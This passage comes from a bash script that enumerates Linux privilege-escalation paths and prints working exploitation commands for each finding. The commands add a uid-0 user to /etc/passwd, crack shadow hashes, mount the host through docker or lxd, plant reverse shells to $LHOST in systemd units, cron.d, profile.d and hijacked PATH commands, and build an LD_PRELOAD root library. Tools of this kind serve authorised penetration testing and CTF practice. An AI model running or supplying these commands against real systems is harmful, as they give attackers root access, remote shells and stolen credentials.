$(printf '%s\n' "$tbody" | sed 's/^/  /')}
Not a GTFOBins binary, so the way in is in what it does: files and modules it loads (and whether
you can write them), commands it calls without a path, and what it does with your arguments
and environment. Anything it uses that you can write is listed under the root-run files." \
                "$([ -r "$tgt" ] && printf 'cat %s' "$tgt" || printf 'sudo %s   # unreadable: run it without arguments to see its usage' "$st")
sudo -l"
        done
    done
fi

# Environment that survives into a sudo command steers the interpreter it runs.
if [ "$IS_ROOT" -eq 0 ] && [ -n "$SUDO_OUTPUT" ]; then
    SUDO_ENV=$(printf '%s\n' "$SUDO_OUTPUT" | grep -oE '!env_reset|env_keep\+?="[^"]*"|env_keep\+?=[^,"]+|SETENV:[^,]*' \
        | grep -E 'SETENV|!env_reset|PYTHON|PERL|RUBY|NODE_|BASH_ENV|GEM_|CLASSPATH|JAVA_|[="[:space:]]ENV|[="[:space:]]PATH|LD_AUDIT|GCONV' \
        | sort -u)
    [ -n "$SUDO_ENV" ] && add_finding HIGH "sudo lets your environment through to the command" \
        "$(printf '%s\n' "$SUDO_ENV" | sed 's/^[[:space:]]*//' | cap_list 8)
SETENV lets you set any variable on the command line; env_keep keeps the named ones.
PYTHONPATH / PERL5LIB / RUBYLIB / NODE_PATH decide where a script's modules are loaded from,
PERL5OPT / NODE_OPTIONS / BASH_ENV inject code, PATH decides which helper commands it finds." \
        "sudo -l"

    SUDO_WILD=$(printf '%s\n' "$SUDO_OUTPUT" | grep -E '^[[:space:]]+\(' | grep -F '*' | sed 's/^[[:space:]]*//')
    [ -n "$SUDO_WILD" ] && add_finding HIGH "sudo rule with a wildcard in its arguments" \
        "$(printf '%s\n' "$SUDO_WILD" | cap_list 6)
A * in a sudoers rule also matches spaces and slashes, so it accepts extra arguments and
../ path traversal beyond what the rule seems to allow." \
        "sudo -l"
fi

# readable sudoers: the rules of every account, not only yours
SUDOERS_READ=$(for sf in /etc/sudoers /etc/sudoers.d/*; do
    [ -f "$sf" ] && [ -r "$sf" ] || continue
    grep -vE '^[[:space:]]*(#|$)|^Defaults[[:space:]]+(env_reset|mail_badpass|use_pty|secure_path)|^[@#]includedir' "$sf" 2>/dev/null \
        | sed "s|^|$sf: |"
done)
if [ -n "$SUDOERS_READ" ]; then
    SR_SEV=INFO
    [ "$IS_ROOT" -eq 0 ] && printf '%s\n' "$SUDOERS_READ" | grep -q 'NOPASSWD' && SR_SEV=MED
    add_finding "$SR_SEV" "Readable sudoers rules (all accounts)" \
        "$(printf '%s\n' "$SUDOERS_READ" | head -25)
Shows which accounts and groups are one step from root, and through which commands." \
        "cat /etc/sudoers /etc/sudoers.d/* 2>/dev/null"
fi

# ========================= PASSWD / SHADOW =========================
if [ "$IS_ROOT" -eq 0 ]; then
[ -w /etc/passwd ] && add_finding CRIT "/etc/passwd is writable" \
    "Append a uid-0 user with a known password" \
    "openssl passwd -1 -salt x pwned
# paste the hash below:
echo 'pwned:\$1\$x\$<HASH>:0:0:root:/root:/bin/bash' >> /etc/passwd
su pwned   # password: pwned"

[ -r /etc/shadow ] && add_finding CRIT "/etc/shadow is readable" \
    "Crack hashes offline" \
    "cat /etc/shadow
unshadow /etc/passwd /etc/shadow > /tmp/unshadowed
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/unshadowed"

[ -w /etc/shadow ] && add_finding CRIT "/etc/shadow is writable" \
    "Overwrite root's hash directly" \
    "openssl passwd -6 -salt x pwned
# replace root's 2nd field in /etc/shadow with that hash, then:
su root   # password: pwned"
fi

EMPTY_PW=$(awk -F: '($2 == "") {print $1}' /etc/passwd 2>/dev/null)
[ -n "$EMPTY_PW" ] && add_finding CRIT "Users with an empty password" "$EMPTY_PW" \
    "su - $(echo "$EMPTY_PW" | head -1)"

HASH_IN_PASSWD=$(awk -F: '($2 != "x" && $2 != "*" && $2 != "!" && $2 != "!!" && $2 != "") {print $1 ":" $2}' /etc/passwd 2>/dev/null)
[ -n "$HASH_IN_PASSWD" ] && add_finding HIGH "Password hashes stored in /etc/passwd" "$HASH_IN_PASSWD" \
    "echo '$(echo "$HASH_IN_PASSWD" | head -1)' > /tmp/h
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/h"

# ======================= GROUP MEMBERSHIPS =========================
for grp in docker lxd lxc disk shadow adm video sudo wheel; do
    echo "$MY_GROUPS" | grep -qw "$grp" || continue
    case "$grp" in
        docker) add_finding CRIT "Member of group 'docker' = root" \
            "The docker socket mounts the host filesystem" \
            "docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh" ;;
        lxd|lxc) add_finding CRIT "Member of group '$grp' = root" \
            "Privileged container with the host disk mounted" \
            "lxc init ubuntu:18.04 pwn -c security.privileged=true
lxc config device add pwn host disk source=/ path=/mnt/root recursive=true
lxc start pwn
lxc exec pwn /bin/sh
# then: chroot /mnt/root" ;;
        disk) add_finding CRIT "Member of group 'disk' = root" \
            "Raw block-device access bypasses file permissions" \
            "df -h /    # find the device, e.g. /dev/sda1
debugfs /dev/sda1
# at the debugfs prompt:  cat /etc/shadow" ;;
        shadow) add_finding HIGH "Member of group 'shadow'" \
            "Read password hashes" \
            "cat /etc/shadow
unshadow /etc/passwd /etc/shadow > /tmp/unshadowed
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/unshadowed" ;;
        adm) add_finding MED "Member of group 'adm'" \
            "Read system logs — harvest credentials" \
            "grep -rniE 'passw|secret|token|api[_-]?key' /var/log/ 2>/dev/null | head -40" ;;
        video) add_finding MED "Member of group 'video'" \
            "Capture the console framebuffer" \
            "cat /dev/fb0 > /tmp/screen.raw
# width x height:
cat /sys/class/graphics/fb0/virtual_size" ;;
        sudo|wheel) add_finding INFO "Member of group '$grp'" \
            "Password-based sudo likely available" \
            "sudo -l" ;;
    esac
done

ps_snap
# ===================== WRITABLE CRON / SYSTEMD =====================
CRON_W=""
if [ "$IS_ROOT" -eq 0 ]; then
    for crontab_file in /etc/crontab /etc/cron.d/*; do
        [ -r "$crontab_file" ] || continue
        while IFS= read -r line; do
            for script_path in $(echo "$line" | tr ' \t' '\n' | grep '^/'); do
                resolved=$(resolve_script "$script_path") || continue
                CRON_W="${CRON_W}${resolved}
"
            done
        done < <(grep -vE '^\s*#|^\s*$' "$crontab_file" 2>/dev/null)
    done
    for crondir in /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly; do
        [ -d "$crondir" ] || continue
        for script in "$crondir"/*; do
            resolved=$(resolve_script "$script") || continue
            CRON_W="${CRON_W}${resolved}
"
        done
    done
fi
CRON_W=$(printf '%s' "$CRON_W" | grep -v '^$' | sort -u)
if [ -n "$CRON_W" ]; then
    TARGET=$(echo "$CRON_W" | head -1)
    add_finding CRIT "Writable script executed by cron (as root)" \
        "$(echo "$CRON_W" | cap_list 8)" \
        "echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> $TARGET
# wait for the cron interval to fire, then:
/tmp/rootbash -p"
fi

CRON_OTHER=""
for cronbase in /var/spool/cron/crontabs /var/spool/cron; do
    [ -d "$cronbase" ] || continue
    for uc in "$cronbase"/*; do
        [ -f "$uc" ] && [ -r "$uc" ] || continue
        [ "$(basename "$uc")" = "$ME" ] && continue
        CRON_OTHER="${CRON_OTHER}  $uc:
$(grep -vE '^\s*#|^\s*$' "$uc" 2>/dev/null | sed 's/^/    /')
"
    done
done
[ -n "$CRON_OTHER" ] && add_finding MED "Readable crontabs of other users" "$CRON_OTHER" ""

SVC_W=""
if [ "$IS_ROOT" -eq 0 ]; then
    for svcdir in /etc/systemd/system /usr/lib/systemd/system /lib/systemd/system /run/systemd/system; do
        [ -d "$svcdir" ] || continue
        while IFS= read -r svc; do
            [ -n "$svc" ] && [ -w "$svc" ] || continue
            SVC_W="${SVC_W}${svc}
"
        done < <(find "$svcdir" -maxdepth 1 \( -name '*.service' -o -name '*.timer' \
            -o -name '*.socket' -o -name '*.path' \) -type f 2>/dev/null)
    done
fi
SVC_W=$(printf '%s' "$SVC_W" | grep -v '^$' | sort -u)
if [ -n "$SVC_W" ]; then
    SVC_N=$(echo "$SVC_W" | wc -l | tr -d ' ')
    TARGET=$(echo "$SVC_W" | head -1)
    SVC_NAME=$(basename "$TARGET")
    SVC_BASE=$(basename "$TARGET" .service)
    SVC_DIR=$(dirname "$TARGET")

    # What the unit currently says. User= decides whose privileges you get,
    # Restart= decides whether killing the process is enough to re-trigger it.
    SVC_USER=$(grep -ihE '^[[:space:]]*User=' "$TARGET" 2>/dev/null | head -1 | cut -d= -f2- | tr -d '[:space:]')
    SVC_EXEC=$(grep -ihE '^[[:space:]]*ExecStart=' "$TARGET" 2>/dev/null | head -1 | cut -d= -f2-)
    SVC_RESTART=$(grep -ihE '^[[:space:]]*Restart=' "$TARGET" 2>/dev/null | head -1 | cut -d= -f2- | tr -d '[:space:]')

    SVC_DETAIL="$(echo "$SVC_W" | cap_list 8)
unit:     $TARGET
User=     ${SVC_USER:-(unset, so it runs as root)}
ExecStart=${SVC_EXEC:-(none found)}
Restart=  ${SVC_RESTART:-(unset)}"
    if [ -n "$SVC_USER" ] && [ "$SVC_USER" != root ]; then
        SVC_DETAIL="${SVC_DETAIL}
note:     User=$SVC_USER, so you must set User=root or drop the line to gain root"
    fi

    # sed -i rewrites via a temp file in the same directory, so it fails when
    # the file is writable but its directory is not. cp only needs the file.
    if [ -w "$SVC_DIR" ]; then
        SVC_WRITE="# $SVC_DIR is writable, so an in-place edit works:
sed -i 's|^ExecStart=.*|ExecStart=/bin/bash -c \"bash -i >\& /dev/tcp/$LHOST/$LPORT 0>\&1\"|' $TARGET
sed -i 's|^User=.*|User=root|' $TARGET"
    else
        SVC_WRITE="# $SVC_DIR is NOT writable, so sed -i fails here: it writes a
# temp file next to the target and then renames it. Build the file in /tmp and
# copy it over instead — cp only needs write permission on the file itself.
cat > /tmp/$SVC_NAME <<'EOF'
[Unit]
Description=$SVC_BASE
[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'
[Install]
WantedBy=multi-user.target
EOF
cp /tmp/$SVC_NAME $TARGET
cat $TARGET   # verify the overwrite landed"
    fi

    # Editing the unit is only half of it; systemd still has to re-read and
    # start it. Pick whichever trigger this box actually grants.
    if [ -n "$SUDO_REBOOT_CMD" ]; then
        SVC_TRIGGER="# You have passwordless $SUDO_REBOOT_CMD, and a reboot
# does the daemon-reload and the service start for you on the way back up.
# Start the listener on $LHOST FIRST, then:
$SUDO_REBOOT_CMD"
    elif [ -n "$SUDO_RELOAD_CMD" ] || [ -n "$SUDO_RESTART_CMD" ]; then
        SVC_TRIGGER="# sudo lets you drive systemctl directly.
${SUDO_RELOAD_CMD:-sudo systemctl daemon-reload}
${SUDO_RESTART_CMD:-sudo systemctl restart} $SVC_BASE"
    elif [ "$SVC_RESTART" = "on-failure" ] || [ "$SVC_RESTART" = "always" ]; then
        SVC_TRIGGER="# Restart=$SVC_RESTART, so killing the process makes systemd
# start it again. This only picks up your new ExecStart once the unit has been
# re-read, so it works after a daemon-reload or a reboot you did not cause.
pkill -f '$(printf '%s' "${SVC_EXEC:-$SVC_BASE}" | awk '{print $1}')'"
    else
        SVC_TRIGGER="# No passwordless reboot/systemctl and Restart is ${SVC_RESTART:-unset},
# so you need to wait for a reboot or find another way to reload systemd.
systemctl cat $SVC_BASE
sudo -l"
    fi

    add_finding CRIT "Writable systemd unit file ($SVC_N found)" \
        "$SVC_DETAIL" \
        "# 1. Listener on your box
nc -lnvp $LPORT

# 2. Overwrite the unit
$SVC_WRITE

# 3. Make systemd pick up the new unit
$SVC_TRIGGER"
fi

# ================== WRITABLE DROP-IN DIRECTORIES ===================
# A writable directory is stronger than a writable file: you add your own
# file instead of having to edit one, and no existing content is disturbed.
if [ "$IS_ROOT" -eq 0 ]; then
for dropdir in /etc/sudoers.d /etc/cron.d /etc/systemd/system /etc/cron.hourly \
    /etc/cron.daily /etc/profile.d /etc/ld.so.conf.d /etc/init.d; do
    [ -d "$dropdir" ] && [ -w "$dropdir" ] || continue
    case "$dropdir" in
        /etc/sudoers.d)
            add_finding MED "/etc/sudoers.d is writable" \
                "sudo ignores files here that are not owned by root, so a file you create yourself
is skipped. It still lets you rename or remove existing rule files, and it becomes
direct root as soon as you can create a root-owned file (NFS, a root job that copies)." \
                "ls -la /etc/sudoers.d/" ;;
        /etc/cron.d)
            add_finding CRIT "/etc/cron.d is writable — drop in a root cron job" \
                "Files here run as the user named in the 5th field." \
                "printf '* * * * * root bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1\n' > /etc/cron.d/pwn
nc -lnvp $LPORT   # fires within a minute" ;;
        /etc/systemd/system)
            add_finding CRIT "/etc/systemd/system is writable — drop in a unit" \
                "You still need systemd to load it: a sudo-allowed systemctl, or a reboot." \
                "cat > /etc/systemd/system/pwn.service <<'EOF'
[Unit]
Description=pwn
[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1'
[Install]
WantedBy=multi-user.target
EOF
nc -lnvp $LPORT
sudo systemctl enable --now pwn   # or wait for / trigger a reboot" ;;
        /etc/cron.hourly|/etc/cron.daily)
            add_finding CRIT "$dropdir is writable — drop in a root script" \
                "run-parts executes everything here as root." \
                "printf '#!/bin/bash\nbash -i >& /dev/tcp/$LHOST/$LPORT 0>&1\n' > $dropdir/pwn
chmod +x $dropdir/pwn
nc -lnvp $LPORT   # fires on the next cron interval" ;;
        /etc/profile.d)
            add_finding HIGH "/etc/profile.d is writable — runs on every login shell" \
                "Executed for any user that opens a login shell, root included." \
                "printf 'bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1\n' > /etc/profile.d/pwn.sh
nc -lnvp $LPORT   # fires when root next logs in" ;;
        /etc/ld.so.conf.d)
            add_finding HIGH "/etc/ld.so.conf.d is writable" \
                "Add a directory you control to the loader search path." \
                "echo /tmp/evil > /etc/ld.so.conf.d/pwn.conf
# then place a malicious .so there and wait for ldconfig" ;;
        /etc/init.d)
            add_finding HIGH "/etc/init.d is writable" \
                "SysV init scripts run as root at boot." \
                "ls -la /etc/init.d/" ;;
    esac
done
fi

# ======================= DOCKER / CONTAINER ========================
# Write access to the socket is root, with or without the docker group.
for sock in /var/run/docker.sock /run/docker.sock /var/run/docker/docker.sock; do
    [ -S "$sock" ] && [ -w "$sock" ] || continue
    add_finding CRIT "Writable docker socket: $sock" \
        "Talking to this socket means creating a container that mounts the host." \
        "docker -H unix://$sock run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh
# no docker client on the box? drive the API directly:
curl -s --unix-socket $sock http://localhost/version"
    break
done

# ===================== WRITABLE PATH / LD / ETC ====================

# Commands that root-run units and cron jobs call WITHOUT an absolute path.
# A writable PATH directory is only useful if something actually resolves
# through it, so collect the real candidates instead of printing <CMD>.
collect_bare_commands() {
    # A name defined as a shell function inside the same script is never
    # resolved through PATH, so it cannot be hijacked.
    local fnames
    fnames=$(for f in /etc/cron.hourly/* /etc/cron.daily/* /etc/cron.weekly/* /etc/cron.monthly/*; do
        [ -r "$f" ] && [ -f "$f" ] || continue
        sed -nE 's/^[[:space:]]*(function[[:space:]]+)?([a-zA-Z_][a-zA-Z0-9_]*)[[:space:]]*\(\).*/\2/p' "$f" 2>/dev/null
    done | sort -u)

    {
        # systemd Exec* values: take the first token of each
        for d in /etc/systemd/system /usr/lib/systemd/system /lib/systemd/system; do
            [ -d "$d" ] || continue
            grep -rhiE '^[[:space:]]*Exec(Start|StartPre|StartPost|Stop|Reload)=' "$d" 2>/dev/null
        done | sed 's/^[^=]*=//' | sed 's/^[[:space:]]*[-+!@]*//' | awk '{print $1}'

        # /etc/crontab and /etc/cron.d: 5 time fields, then user, then command
        grep -hvE '^[[:space:]]*(#|$)' /etc/crontab /etc/cron.d/* 2>/dev/null \
            | grep -vE '^[[:space:]]*[A-Z_]+[[:space:]]*=' \
            | awk 'NF>6 {print $7}'

        # user crontabs: 5 time fields, then the command
        { crontab -l 2>/dev/null; cat /var/spool/cron/crontabs/* /var/spool/cron/* 2>/dev/null; } \
            | grep -hvE '^[[:space:]]*(#|$)' \
            | grep -vE '^[[:space:]]*[A-Z_]+[[:space:]]*=' \
            | awk 'NF>5 {print $6}'

        # cron.* run-parts scripts are plain shell: every command they invoke
        for f in /etc/cron.hourly/* /etc/cron.daily/* /etc/cron.weekly/* /etc/cron.monthly/*; do
            [ -r "$f" ] && [ -f "$f" ] || continue
            grep -hoE '(^|[;&|`]|\$\()[[:space:]]*[a-zA-Z][a-zA-Z0-9._-]{1,30}' "$f" 2>/dev/null \
                | sed 's/^[;&|`$( ]*//'
        done
    } 2>/dev/null \
        | grep -vE '^$|^/' \
        | grep -E '^[a-z][a-z0-9._-]*$' \
        | grep -vxE 'then|else|elif|fi|do|done|if|for|while|case|esac|in|return|exit|local|test|echo|true|false|set|unset|shift|read|eval|exec|source|function|break|continue|cd|then|export' \
        | { [ -n "$fnames" ] && grep -vxF "$fnames" || cat; } \
        | sort -u
}

# Would dropping CMD into WDIR beat the real binary? True when CMD resolves
# nowhere, or when WDIR comes before the real location in PATH.
is_hijackable() {
    local cmd="$1" wdir="$2" real rdir d
    real=$(command -v "$cmd" 2>/dev/null) || return 0
    case "$real" in /*) ;; *) return 1 ;; esac
    rdir=$(dirname "$real")
    [ "$rdir" = "$wdir" ] && return 1
    local pd; IFS=':' read -ra pd <<< "$PATH"
    for d in "${pd[@]}"; do
        [ "$d" = "$wdir" ] && return 0
        [ "$d" = "$rdir" ] && return 1
    done
    return 1
}

if [ "$IS_ROOT" -eq 0 ]; then
BARE_CMDS=""
PATH_WRITABLE=0
IFS=':' read -ra PDIRS <<< "$PATH"
for dir in "${PDIRS[@]}"; do
    [ -n "$dir" ] && [ -d "$dir" ] && [ -w "$dir" ] && PATH_WRITABLE=1
done
[ "$PATH_WRITABLE" -eq 1 ] && BARE_CMDS=$(collect_bare_commands)

for dir in "${PDIRS[@]}"; do
    [ -n "$dir" ] && [ -d "$dir" ] && [ -w "$dir" ] || continue

    HIJACKABLE=""
    while IFS= read -r c; do
        [ -n "$c" ] || continue
        is_hijackable "$c" "$dir" && HIJACKABLE="${HIJACKABLE}${c}
"
    done <<< "$BARE_CMDS"
    HIJACKABLE=$(printf '%s' "$HIJACKABLE" | grep -v '^$')

    if [ -n "$HIJACKABLE" ]; then
        FIRST_CMD=$(printf '%s\n' "$HIJACKABLE" | head -1)
        add_finding HIGH "Writable PATH directory: $dir" \
            "Called without an absolute path by a root unit or cron job, and
would resolve through $dir (PATH order checked against your own PATH;
cron and systemd use their own, so confirm before relying on it):
$(printf '%s\n' "$HIJACKABLE" | cap_list 10)" \
            "printf '#!/bin/bash\nbash -i >& /dev/tcp/$LHOST/$LPORT 0>&1\n' > $dir/$FIRST_CMD
chmod +x $dir/$FIRST_CMD
nc -lnvp $LPORT   # then wait for root to run $FIRST_CMD"
    else
        add_finding MED "Writable PATH directory: $dir" \
            "Nothing to hijack: no command invoked without an absolute path by the
units and crontabs you can read resolves through this directory. Still worth
re-checking if you gain access to more of /etc later." \
            "ls -la $dir"
    fi
done

if [ -w /etc/ld.so.preload ] 2>/dev/null; then
    add_finding CRIT "/etc/ld.so.preload is writable" "Global library preload = root on next command" \
        "cat >/tmp/pe.c <<'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() { unsetenv(\"LD_PRELOAD\"); setgid(0); setuid(0); system(\"/bin/sh\"); }
EOF
gcc -fPIC -shared -o /tmp/pe.so /tmp/pe.c -nostartfiles
echo /tmp/pe.so > /etc/ld.so.preload"
elif [ ! -e /etc/ld.so.preload ] && [ -w /etc ] 2>/dev/null; then
    add_finding CRIT "/etc is writable — can create /etc/ld.so.preload" "Global library preload" \
        "echo /tmp/pe.so > /etc/ld.so.preload"
fi

# Loader configuration: /etc/ld.so.conf usually only says "include
# /etc/ld.so.conf.d/*.conf", so follow the includes to the real directories.
LDCONF_FILES="/etc/ld.so.conf"
for _pass in 1 2; do
    for lcf in $LDCONF_FILES; do
        [ -r "$lcf" ] || continue
        while read -r kw pat _; do
            [ "$kw" = include ] && [ -n "$pat" ] || continue
            case "$pat" in /*) ;; *) pat="/etc/$pat" ;; esac
            incdir=$(dirname "$pat")
            if [ "$_pass" -eq 1 ] && [ "$incdir" != /etc/ld.so.conf.d ] && incw=$(why_writable "$incdir"); then
                add_finding HIGH "Loader configuration is included from a directory you can write: $incdir" \
                    "$lcf: include $pat
$incdir: $incw
A .conf file placed here adds directories to the library search path at the next ldconfig run." \
                    "cat $lcf
ls -ld $incdir"
            fi
            for g in $pat; do
                [ -f "$g" ] || continue
                case " $LDCONF_FILES " in *" $g "*) ;; *) LDCONF_FILES="$LDCONF_FILES $g" ;; esac
            done
        done < "$lcf"
    done
done
for lcf in $LDCONF_FILES; do
    [ -r "$lcf" ] || continue
    while IFS= read -r libdir; do
        libdir=${libdir%%#*}; libdir=$(printf '%s' "$libdir" | tr -d '[:space:]')
        case "$libdir" in ''|include*|hwcap*) continue ;; esac
        case "$libdir" in /*) ;; *) continue ;; esac
        ldw=$(why_writable "$libdir") || continue
        ldsev=HIGH
        ldlibs=$(ls "$libdir" 2>/dev/null | grep -E '\.so' | head -5 | tr '\n' ' ')
        [ -n "$ldlibs" ] && ldsev=CRIT
        add_finding "$ldsev" "Library directory in the loader search path that you can write: $libdir" \
            "listed in $lcf
$libdir: $ldw
libraries currently there: ${ldlibs:-(none)}
Every dynamically linked program, setuid ones included, loads libraries from the trusted
loader path. A library that is already here can be replaced directly; a new one is picked
up after the next ldconfig run." \
            "cat $lcf
ls -la $libdir
ldconfig -p | grep -F '$libdir'"
    done < "$lcf"
done

ETC_W=""
for etcfile in /etc/sudoers /etc/crontab /etc/ssh/sshd_config /etc/ld.so.conf \
    /etc/environment /etc/profile /etc/bash.bashrc /etc/pam.d/common-auth /etc/pam.d/su \
    /etc/fstab /etc/exports /etc/anacrontab /etc/logrotate.conf /etc/rsyslog.conf; do
    [ -w "$etcfile" ] 2>/dev/null || continue
    case "$etcfile" in
        /etc/sudoers) add_finding CRIT "/etc/sudoers is writable" "" \
            "echo '$ME ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers
sudo su -" ;;
        /etc/crontab) add_finding CRIT "/etc/crontab is writable" "" \
            "echo '* * * * * root cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /etc/crontab
# wait a minute, then:
/tmp/rootbash -p" ;;
        *) ETC_W="${ETC_W}  ${etcfile}
" ;;
    esac
done
[ -n "$ETC_W" ] && add_finding HIGH "Other writable /etc config files" "$ETC_W" \
    "# Review what root reads from these"
fi

# =============================== NFS ===============================
EXPORTS=$(cat /etc/exports /etc/exports.d/*.exports 2>/dev/null | grep -vE '^[[:space:]]*(#|$)')
if printf '%s\n' "$EXPORTS" | grep -q "no_root_squash"; then
    SHARE=$(printf '%s\n' "$EXPORTS" | grep "no_root_squash" | awk '{print $1}' | head -1)
    NFS_HOST=$(hostname -I 2>/dev/null | awk '{print $1}'); [ -n "$NFS_HOST" ] || NFS_HOST='<target-ip>'
    add_finding HIGH "NFS export with no_root_squash: $(printf '%s\n' "$EXPORTS" | grep "no_root_squash" | awk '{print $1}' | tr '\n' ' ')" \
        "$(printf '%s\n' "$EXPORTS" | grep 'no_root_squash')
Root on a client that may mount the export stays root on it (needs a machine the export allows)." \
        "# ---- on YOUR attacking box, as root ----
mkdir -p /mnt/nfs
mount -o rw,vers=3 $NFS_HOST:$SHARE /mnt/nfs
cp /bin/bash /mnt/nfs/rootbash
chmod +s /mnt/nfs/rootbash
# ---- back on the target ----
$SHARE/rootbash -p"
fi
EXP_ANON0=$(printf '%s\n' "$EXPORTS" | grep -E 'anon(uid|gid)=0([,)]|$)')
[ -n "$EXP_ANON0" ] && add_finding CRIT "NFS export maps clients to uid 0 (anonuid=0)" \
    "$(printf '%s\n' "$EXP_ANON0" | cap_list 6)
Squashed users are mapped to the anonymous uid. With anonuid=0 that is root, so with all_squash
every client user writes to the export as root; no_root_squash is not needed for the same effect." \
    "cat /etc/exports /etc/exports.d/*.exports 2>/dev/null
showmount -e 127.0.0.1 2>/dev/null"

# ================== CUSTOM CRON JOBS / USER CRONTAB ================
# Everything in this block only reads. It lists what runs, who owns it and
# whether you can modify it; what to do with that is left to the operator.

# Paths named on a cron line -> existing regular files, one per line.
cron_line_files() {
    local p rp
    for p in $(printf '%s\n' "$1" | tr ' \t;|&()<>"'"'" '\n' | grep '^/'); do
        rp=$(readlink -f "$p" 2>/dev/null) || continue
        [ -f "$rp" ] || continue
        case "$rp" in /dev/*|/proc/*|/sys/*) continue ;; esac
        printf '%s\n' "$rp"
    done | sort -u
}

CRON_LINE_RE='^[[:space:]]*(#|$)|^[[:space:]]*[A-Za-z_]+[[:space:]]*='

# System crontabs: anything that is not a stock run-parts/anacron line was put
# there by an admin, and is the most likely place for a root job you can reach.
CRON_CUSTOM=""
CRON_FREQUENT=0
CRON_DIRW=""
for cf in /etc/crontab /etc/anacrontab /etc/cron.d/*; do
    [ -f "$cf" ] && [ -r "$cf" ] || continue
    case "$cf" in /etc/cron.d/*) is_packaged "$cf" && continue ;; esac
    while IFS= read -r line; do
        case "$line" in *run-parts*|*anacron*) continue ;; esac
        note=""
        case "${line%%[[:space:]]*}" in
            '*'|'*/'*) note="   <- runs every few minutes"; CRON_FREQUENT=1 ;;
            @reboot)   note="   <- runs at boot" ;;
        esac
        CRON_CUSTOM="${CRON_CUSTOM}${cf}: ${line}${note}
"
        while IFS= read -r rp; do
            [ -n "$rp" ] || continue
            wflag=""
            if [ "$IS_ROOT" -eq 0 ]; then
                d=$(dirname "$rp")
                if [ -w "$rp" ]; then
                    wflag="   <- WRITABLE by you"
                elif [ -w "$d" ]; then
                    wflag="   <- its directory is writable by you"
                    is_execish "$rp" && CRON_DIRW="${CRON_DIRW}${rp}  (in $d)
"
                fi
            fi
            CRON_CUSTOM="${CRON_CUSTOM}    $(ls -ld "$rp" 2>/dev/null)${wflag}
"
        done <<< "$(cron_line_files "$line")"
    done < <(grep -vE "$CRON_LINE_RE" "$cf" 2>/dev/null)
done
if [ -n "$CRON_CUSTOM" ]; then
    CSEV=MED
    [ "$CRON_FREQUENT" -eq 1 ] && CSEV=HIGH
    add_finding "$CSEV" "Non-default system cron jobs (not run-parts/anacron)" \
        "$(printf '%s' "$CRON_CUSTOM" | grep -v '^$' | head -30)
Read each script: what does it run, and on which files and directories?" \
        "cat /etc/crontab
ls -la /etc/cron.d/"
fi
CRON_DIRW=$(printf '%s' "$CRON_DIRW" | grep -v '^$' | sort -u)
if [ -n "$CRON_DIRW" ]; then
    add_finding CRIT "Cron-run script sits in a directory you can write" \
        "$(printf '%s\n' "$CRON_DIRW" | cap_list 8)
The file itself is read-only for you, but write access to its directory
lets the file be replaced." \
        "ls -ld $(dirname "$(printf '%s\n' "$CRON_DIRW" | head -1 | awk '{print $1}')")"
fi

# The current user's own crontab. A job that runs as you is not root by
# itself, but root tools (scanners, backup jobs) may act on what it touches.
if [ "$IS_ROOT" -eq 0 ]; then
    UCRON=$(crontab -l 2>/dev/null | grep -vE "$CRON_LINE_RE")
    if [ -n "$UCRON" ]; then
        UCRON_DETAIL=""
        UCRON_W=0
        while IFS= read -r line; do
            [ -n "$line" ] || continue
            UCRON_DETAIL="${UCRON_DETAIL}${line}
"
            while IFS= read -r rp; do
                [ -n "$rp" ] || continue
                case "$rp" in *.log|*.log.*|*.out|*.txt|*.pid) continue ;; esac
                if [ -w "$rp" ]; then
                    UCRON_W=1
                    UCRON_DETAIL="${UCRON_DETAIL}    $(ls -ld "$rp" 2>/dev/null)   <- WRITABLE by you
"
                    # Paths the script itself references: where its effects land.
                    while IFS= read -r tp; do
                        [ -n "$tp" ] && [ -e "$tp" ] || continue
                        UCRON_DETAIL="${UCRON_DETAIL}      touches: $(ls -ld "$tp" 2>/dev/null)
"
                    done <<< "$(grep -oE '/[A-Za-z0-9._/-]+' "$rp" 2>/dev/null \
                        | grep -vE '^/(bin|sbin|usr|lib|lib64|dev|proc|sys)(/|$)' | sort -u | head -8)"
                else
                    UCRON_DETAIL="${UCRON_DETAIL}    $(ls -ld "$rp" 2>/dev/null)
"
                fi
            done <<< "$(cron_line_files "$line")"
        done <<< "$UCRON"
        if [ "$UCRON_W" -eq 1 ]; then
            add_finding MED "Your crontab runs scripts you can modify" \
                "$(printf '%s' "$UCRON_DETAIL" | grep -v '^$' | head -30)
Runs as $ME, so not root on its own. Check whether a root process acts on
the files or directories these scripts touch." \
                "crontab -l"
        else
            add_finding INFO "Your crontab has entries" \
                "$(printf '%s' "$UCRON_DETAIL" | grep -v '^$' | head -20)" \
                "crontab -l"
        fi
    fi
fi

# ================== ROOT WRITING INTO USER SPACE ===================
# A root-owned file inside a directory you own means a root process (cron
# job, service, scanner) works in space you control.
if [ "$IS_ROOT" -eq 0 ]; then
    MYDIRS=$( { [ -d "$HOME" ] && [ -O "$HOME" ] && printf '%s\n' "$HOME"
        timeout 10 find / /opt /srv /var /var/www -xdev -mindepth 1 -maxdepth 2 -type d -user "$ME" \
            -not -path '/tmp/*' -not -path '/var/tmp/*' -not -path '/home/*' \
            -not -path '/run/*' -not -path '/dev/*' 2>/dev/null; } | sort -u)
    ROOT_IN_MINE=$(printf '%s\n' "$MYDIRS" | while IFS= read -r d; do
        [ -n "$d" ] && [ -d "$d" ] || continue
        timeout 10 find "$d" -xdev -maxdepth 4 -user root -type f \
            -not -path '*/.cache/*' -not -path '*/node_modules/*' \
            -exec ls -ld {} + 2>/dev/null
    done | sort -u | head -20)
    if [ -n "$ROOT_IN_MINE" ]; then
        add_finding MED "Root-owned files inside directories you own" \
            "$(printf '%s\n' "$ROOT_IN_MINE" | cap_list 10)
